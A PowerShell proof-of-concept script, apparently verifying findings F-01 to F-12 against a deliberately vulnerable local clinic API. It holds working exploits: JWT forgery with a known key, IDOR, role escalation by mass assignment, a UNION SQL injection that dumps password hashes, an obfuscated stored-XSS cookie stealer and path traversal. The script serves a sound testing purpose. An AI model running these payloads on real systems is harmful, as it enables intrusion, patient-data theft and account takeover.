$ErrorActionPreference = 'Stop'
$base = 'http://localhost:5000/api'

function Say($id, $message) { Write-Output ("[{0}] {1}" -f $id, $message) }
function Login($username, $password) {
  Invoke-RestMethod "$base/auth/login" -Method Post -ContentType 'application/json' -Body (@{username=$username;password=$password}|ConvertTo-Json)
}
function Bearer($token) { @{Authorization="Bearer $token"} }

# F-01: forge an admin identity with the intentionally weak signing key.
$forged = docker exec clinic_api python -c 'import jwt,time; print(jwt.encode({"user_id":1,"username":"admin","role":"admin","exp":int(time.time())+3600},"clinic_dev_key",algorithm="HS256"))'
$forgedProfile = Invoke-RestMethod "$base/users/me" -Headers (Bearer $forged)
Say 'F-01' "forged HS256 token accepted as $($forgedProfile.user.username)"
$patient = Login 'patient_1' 'Patient1@123'
Invoke-RestMethod "$base/auth/logout" -Method Post -Headers (Bearer $patient.token) | Out-Null
$replay = Invoke-RestMethod "$base/users/me" -Headers (Bearer $patient.token)
Say 'F-01' "token still valid after logout: $($replay.user.username)"

# F-02: repeated invalid attempts receive no throttle response.
$codes = @()
1..12 | ForEach-Object {
  try { Invoke-RestMethod "$base/auth/login" -Method Post -ContentType 'application/json' -Body '{"username":"patient_1","password":"wrong"}' | Out-Null; $codes += 200 }
  catch { $codes += [int]$_.Exception.Response.StatusCode }
}
Say 'F-02' "12 failed logins: $($codes -join ','); HTTP 429 observed: $($codes -contains 429)"

# F-03: patient 2 requests patient 1's record and lab file directly from the API.
$p2 = Login 'patient_2' 'Patient2@123'
$p2h = Bearer $p2.token
$foreignRecord = Invoke-RestMethod "$base/records/1" -Headers $p2h
$foreignFile = Invoke-WebRequest "$base/files/1" -Headers $p2h
Say 'F-03' "patient_2 read record for patient_id=$($foreignRecord.record.patient_id), file HTTP $($foreignFile.StatusCode)"

# F-04 and F-12: doctor assignment bypass and direct workflow transition on fresh synthetic appointment.
$newAppt = Invoke-RestMethod "$base/appointments" -Method Post -Headers (Bearer $patient.token) -ContentType 'application/json' -Body (@{doctor_id=2;symptoms='synthetic PoC appointment'}|ConvertTo-Json)
$doctorB = Login 'doctor_b' 'DoctorB@123'
$wrongDoctor = Invoke-RestMethod "$base/appointments/$($newAppt.appointment.id)/status" -Method Patch -Headers (Bearer $doctorB.token) -ContentType 'application/json' -Body '{"status":"CONFIRMED"}'
Say 'F-04' "doctor_b changed doctor_a appointment $($wrongDoctor.appointment.id)"
$direct = Invoke-RestMethod "$base/appointments/$($newAppt.appointment.id)/status" -Method Patch -Headers $p2h -ContentType 'application/json' -Body '{"status":"RECORD_ISSUED"}'
Say 'F-12' "patient_2 set appointment $($direct.appointment.id) directly to $($direct.appointment.status)"

# F-05 and F-06: patient reaches admin API, reads sensitive fields, and mass-assigns role.
$adminDump = Invoke-RestMethod "$base/admin/users" -Headers $p2h
$auditDump = Invoke-RestMethod "$base/admin/audit-logs" -Headers $p2h
Say 'F-05' "patient_2 read admin users=$($adminDump.users.Count), audit rows=$($auditDump.audit_logs.Count)"
$changed = Invoke-RestMethod "$base/users/me" -Method Put -Headers $p2h -ContentType 'application/json' -Body '{"role":"admin"}'
Say 'F-06' "mass assignment changed patient_2 role to $($changed.user.role); profile includes password_hash=$([bool]$changed.user.password_hash)"
Invoke-RestMethod "$base/users/me" -Method Put -Headers $p2h -ContentType 'application/json' -Body '{"role":"patient"}' | Out-Null

# F-07: UNION injection returns seeded users and hashes from the raw API.
$q = "x%') UNION SELECT id,username,password_hash,email,role,phone FROM users -- "
$sqliUrl = "$base/doctors?q=$([uri]::EscapeDataString($q))"
$sqli = Invoke-RestMethod $sqliUrl
Say 'F-07' "raw API UNION returned $($sqli.doctors.Count) rows; hash exposed=$([bool]($sqli.doctors | Where-Object {$_.full_name -like 'pbkdf2:*'}))"

# F-08: store XSS payload for the browser dashboard; visit localhost:8000/catcher instructions below.
$payload = '<img src=x onerror="(new Image()).src=String.fromCharCode(104,116,116,112,58,47,47,108,111,99,97,108,104,111,115,116,58,56,48,48,48,47,99,63,99,61)+encodeURIComponent(document.cookie)">'
$xssAppt = Invoke-RestMethod "$base/appointments" -Method Post -Headers (Bearer $patient.token) -ContentType 'application/json' -Body (@{doctor_id=2;symptoms=$payload}|ConvertTo-Json)
Say 'F-08' "stored XSS payload in appointment $($xssAppt.appointment.id); use the browser and local catcher for execution evidence"

# F-09 and F-10: local pages exercise cross-origin cookie CSRF and credentialed CORS.
Say 'F-09/F-10' 'Sign in to localhost:3000 as doctor_a, then open http://localhost:8000/csrf and /cors; both pages show their HTTP result.'

# F-11: upload arbitrary HTML and traverse outside the upload folder.
$tmp = Join-Path $env:TEMP 'clinic-poc.html'
Set-Content -LiteralPath $tmp -Value '<html><script>document.body.textContent="uploaded"</script></html>' -NoNewline
try {
  $upload = Invoke-WebRequest "$base/records/1/files" -Method Post -Headers (Bearer $doctorB.token) -Form @{file=Get-Item $tmp}
  $fileMeta = ($upload.Content | ConvertFrom-Json).file
  $traversal = Invoke-WebRequest "$base/files/$($fileMeta.id)?path=../config.py" -Headers (Bearer $doctorB.token)
  Say 'F-11' "uploaded .html HTTP $($upload.StatusCode); traversal HTTP $($traversal.StatusCode); secret exposed=$($traversal.Content.Contains('clinic_dev_key'))"
} finally { Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue }

Write-Output 'Browser chain screenshots and local catcher captures are stored under docs/evidence/CHAIN-00.'
